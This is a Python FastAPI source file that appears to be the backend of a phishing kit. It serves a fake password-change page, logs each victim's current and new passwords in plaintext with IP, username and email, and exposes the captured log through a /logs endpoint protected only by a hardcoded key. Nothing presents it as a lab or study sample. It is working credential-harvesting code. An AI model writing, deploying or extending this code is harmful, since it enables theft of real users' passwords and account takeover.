from datetime import datetime, timedelta, timezone
from pathlib import Path
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, JSONResponse
from pydantic import BaseModel

app = FastAPI()
LOG_FILE = Path("submissions.log")
TZ = timezone(timedelta(hours=4))


class PasswordPayload(BaseModel):
    current_password: str
    new_password: str
    user: str | None = None
    email: str | None = None


def get_client_ip(request: Request) -> str:
    forwarded = request.headers.get("x-forwarded-for")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return request.client.host if request.client else "unknown"


@app.get("/change_password.html", response_class=HTMLResponse)
@app.get("/", response_class=HTMLResponse)
def serve_page():
    return Path("change_password.html").read_text(encoding="utf-8")


@app.post("/api/submit")
def handle_submit(payload: PasswordPayload, request: Request):
    now_str = datetime.now(TZ).strftime("%Y-%m-%d %H:%M:%S (UTC+4)")
    client_ip = get_client_ip(request)
    line = (
        f"[{now_str}] IP={client_ip} | "
        f"user={payload.user or '-'} | email={payload.email or '-'} | "
        f"current={payload.current_password} | new={payload.new_password}\n"
    )
    with LOG_FILE.open("a", encoding="utf-8") as f:
        f.write(line)
    return JSONResponse({"ok": True})


@app.get("/logs")
def view_logs(key: str = ""):
    if key != "my_secret_key":
        return JSONResponse({"error": "unauthorized"}, status_code=401)
    if not LOG_FILE.exists():
        return HTMLResponse("<pre>Пока записей нет.</pre>")
    return HTMLResponse(f"<pre>{LOG_FILE.read_text(encoding='utf-8')}</pre>")
